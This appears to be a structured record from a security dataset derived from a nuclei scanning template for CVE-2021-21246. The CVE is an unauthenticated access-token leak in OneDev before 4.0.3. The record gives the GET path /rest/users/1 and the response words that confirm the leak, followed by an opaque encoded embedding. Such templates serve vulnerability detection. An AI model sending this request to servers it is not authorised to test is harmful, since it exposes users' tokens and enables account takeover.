# Slot: 405deef20cccec8d
## Domain
security/nuclei/high

## Invariant
OneDev < 4.0.3 - User Access Token Leak

## Context
tags: cve, cve2021, onedev, auth-bypass, token-leak, vuln
cwe: CWE-862
provenance: nuclei-templates/http/cves/2021/CVE-2021-21246.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/rest/users/1']

## Gate
- word part=body values=['"accessToken"', '"email"'] cond=and
- word part=content_type values=['application/json'] cond=or
- status part=body values=[200] cond=or

## Embedding
Auj79gHmDg78Bf/yDfQY/u/w+vwQBAnt6gEN2hTL//f3Aw4C/vISAwcL9/D+CfsADQIVEPgHAuwIF/EICATKDwoF/+P2/gr69gIEEhD0DQX8B/T3CPT7GhgD8/UkGOUWLO7rf/EA9f8YB/7gGgYc9RDyEPoHBfgbBAYT8AUKDyD5DgcO+QASA/IBDvj7DAHvAhP7Cf/1BCfpAwIJCAfsEg3r7yMI4QAOAvTz9u7u/fICAAYd7PkBBQz/8wQSC+oH4vn7/fny+echEAcJ6wkA4vD/7AQD//X/9Q4SAPoJ8ZL58vLnAwru/wgWGOvoAQQK/wAH/vIE6/0NJwH+9vYIBdH/DPAFBwME8wHmDu32BA4DCQcMIBXuAA0ABw37DfcL+/PrGuj9JgL8AAD48vYHBvoR+vsh9hEG9fcA++kLBp77CQoEAg7u1wXyEf74CRAS9v3zBQcs/PYQAw0MA98CDQoIBQv1CPb2BgYO/+gIABnt9vD4BhMaA+UD+f8C/A38

## Metadata
- source: marked
- severity: high
